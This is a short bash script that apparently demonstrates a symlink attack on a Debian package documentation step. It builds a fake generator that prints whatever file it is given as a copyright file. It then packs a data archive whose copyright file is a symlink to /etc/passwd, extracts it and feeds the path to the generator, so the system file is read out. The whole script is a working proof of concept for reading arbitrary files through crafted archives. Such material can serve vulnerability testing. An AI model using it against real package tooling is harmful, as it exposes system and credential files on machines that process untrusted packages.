#!/bin/bash
# Create a fake generator
cat << 'GEN' > fake_generator.sh
#!/bin/bash
while [[ "$#" -gt 0 ]]; do
  case $1 in
    --copyright=*) copyright="${1#*=}" ;;
  esac
  shift
done
echo "COPYRIGHT FILE: $copyright"
cat "$copyright"
GEN
chmod +x fake_generator.sh

# Create a malicious deb data archive
rm -rf fake_deb
mkdir -p fake_deb/usr/share/doc/mypkg
ln -s /etc/passwd fake_deb/usr/share/doc/mypkg/copyright

tar -cf data.tar -C fake_deb .

# Fake control
mkdir -p fake_ctrl
echo "Package: mypkg" > fake_ctrl/control
tar -cf control.tar -C fake_ctrl .

tmp="$(mktemp -d)"

tar -xf control.tar -C "$tmp" "./control" || tar -xf control.tar -C "$tmp" "control"

if  tar -xf data.tar -C "$tmp" "usr/share/doc/mypkg/copyright" >/dev/null 2>&1; then
    COPYRIGHT="$tmp/usr/share/doc/mypkg/copyright"
fi

if  tar -xf data.tar -C "$tmp" "./usr/share/doc/mypkg/copyright" >/dev/null 2>&1; then
    COPYRIGHT="$tmp/usr/share/doc/mypkg/copyright"
fi

./fake_generator.sh --control="$tmp/control" --copyright=$COPYRIGHT
